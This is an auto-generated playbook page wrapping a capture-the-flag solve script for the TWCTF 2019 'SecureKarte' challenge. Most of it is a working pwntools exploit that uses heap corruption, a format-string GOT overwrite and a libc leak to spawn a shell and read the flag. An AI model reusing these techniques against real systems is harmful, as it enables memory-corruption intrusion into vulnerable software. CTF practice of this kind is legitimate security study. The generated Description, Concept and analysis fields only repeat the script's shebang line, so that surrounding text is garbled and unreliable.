# SecureKarte

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1790C407EA58CE3B`
> Repository: pwning/public-writeup
> Original path: twctf2019/SecureKarte/solve.py
> Source: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/twctf2019/SecureKarte/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Twctf 2019
**Difficulty:** 

## Description

!/usr/bin/env python -*- coding: utf-8 -*-

## Concept

!/usr/bin/env python -*- coding: utf-8 -*-

## Objective

Use the documented SecureKarte script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- SecureKarte
- miscellaneous
- Python

## Tools

python, pwntools

## Phases

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*-

**Expected:** The script's inputs and assumptions match the target.

### exploitation: SecureKarte

Run the documented SecureKarte script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

host = 'karte.chal.ctf.westerns.tokyo'
port = 10001
r = remote(host ,port)

def add(s,c):
  r.sendlineafter("> ", "1")
  r.recvuntil("> ")
  r.sendline(str(s))
  r.recvuntil("> ")
  r.send(c)
  r.recvuntil("id ")
  return int(r.recvuntil("\n")[:-1])

def modify(i,c):
  r.sendlineafter("> ", "4")
  r.recvuntil("> ")
  r.sendline(str(i))
  r.recvuntil("> ")
  r.send(c)

def free(i):
  r.sendlineafter("> ", "3")
  r.recvuntil("> ")
  r.sendline(str(i))

def chuck(i):
    id1 = add(0x68,"a"*0x67)
    free(id1)

def crack(i):
  r.recvuntil("> ")
  r.send("%{}c%9$hhn".format((s>>(i*8))&0xff).ljust(0x18,"a") + p64(0x602018+i)[:-1])

r.recvuntil("... ")
r.send("a"*0x3f)
t = 0x602145

for i in range(7):
    chuck(i)
  
sh = add(0x21000,"sh")

id1 = add(0x68,"a")
id2 = add(0x68,"a")
free(id1)
free(id2)

modify(id2, p64(t)[0:4])
  
id1 = add(0x18,"a")
id2 = add(0x68,"a")
free(id1)
  
id1 = add(0x68,"a"*0xb + p64(1) + p64(0x602078) + p64(0x0000deadc0bebeef)) 
modify(0,p64(0x0400760)[:6])

r.recvuntil("> ")
r.sendline("5%19$p*")
r.recvuntil("5")

s = int(r.recvuntil("*")[:-1],16) - 0x21b97 + 0x4f440

for i in range(6):
    crack(i)

r.recvuntil("> ")
r.sendline("aaa")
r.recvuntil("> ")
r.sendline("%" + str(sh) + "c")
r.sendline("ls; cat flag*")
r.interactive()

'''
flag
karte
<REDACTED_FLAG>
'''
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `pwning/public-writeup`
- Path: `twctf2019/SecureKarte/solve.py`
- Commit: `f335f8e27289ab8cc74a0bb76006b4c852e37af5`
- URL: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/twctf2019/SecureKarte/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
